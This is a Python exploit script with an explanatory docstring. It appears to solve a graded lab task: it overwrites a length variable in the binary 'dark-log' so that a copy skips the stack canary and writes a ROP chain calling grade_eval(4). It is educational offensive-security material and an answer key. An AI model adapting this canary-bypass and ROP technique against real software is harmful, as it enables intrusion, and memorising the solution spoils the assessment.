#!/usr/bin/env python3
"""Task 4: bypass the stack canary in dark-log and call grade_eval(4).

dark-log is non-PIE with a non-executable, ASLR-randomised stack and is built
with -fstack-protector (a canary at [rbp-0x8]).  input()'s frame is:

    [rbp-0x120]  expression[128]
    [rbp-0xa0]   logMsg[128]
    [rbp-0x20]   int len          (set to 0)
    [rbp-0x1c]   pad[8]
    [rbp-0x8]    canary           (checked before leave/ret)
    [rbp]        saved rbp
    [rbp+8]      return address

After gets() the function copies expression[0..127] to ``logMsg + len``:

    401719  mov  eax, [rbp-0x20]      ; len
    40171c  cdqe
    40171e  lea  rdx, [rbp-0x120]     ; &expression
    401725  sub  rdx, -0x80           ; +128  -> &logMsg
    401729  add  rax, rdx             ; dest = &logMsg + len
    ...      mov [rax+..], [rbp-..]   ; copy 128 bytes expression -> dest

The trick: gets() writes our input over ``len`` (which sits at input offset
256) *before* the copy reads it, so we control the copy destination.  Setting
len = 0xa8 moves dest from &logMsg (rbp-0xa0) to rbp+8 -- exactly the saved
return address -- so the copy writes our ROP chain straight over the return
address while leaving the canary at rbp-0x8 untouched.  The input is kept to
260 bytes so gets() never reaches the canary (offset 280).

ROP chain (same shape as dark-calc-nx, but with dark-log's addresses):

    0x4018a3  pop rdi ; ret   (unaligned decode of 0x4018a2's `41 5f`)
    0x4018a4  ret             (stack-alignment fix for printf)
    0x401677  grade_eval
"""
import sys

POP_RDI_RET = 0x4018A3
RET = 0x4018A4
GRADE_EVAL = 0x401677
GRADE = 4

# ---- ROP chain lives in expression[0..127], gets copied to rbp+8 ----
chain = b""
chain += POP_RDI_RET.to_bytes(8, "little")   # return address slot
chain += GRADE.to_bytes(8, "little")         # rdi = 4
chain += RET.to_bytes(8, "little")           # alignment fix
chain += GRADE_EVAL.to_bytes(8, "little")    # grade_eval(4)
chain = chain.ljust(128, b"\x90")            # expression[128]

# ---- bytes 128..255 land in logMsg, harmless padding ----
body = chain + b"\x90" * 128

# ---- bytes 256..259 overwrite `len`, choosing the copy destination ----
# &logMsg + 0xa8 == (rbp - 0xa0) + 0xa8 == rbp + 8  (the return address)
len_value = (0xa8).to_bytes(4, "little")

payload = body + len_value

sys.stdout.buffer.write(payload)
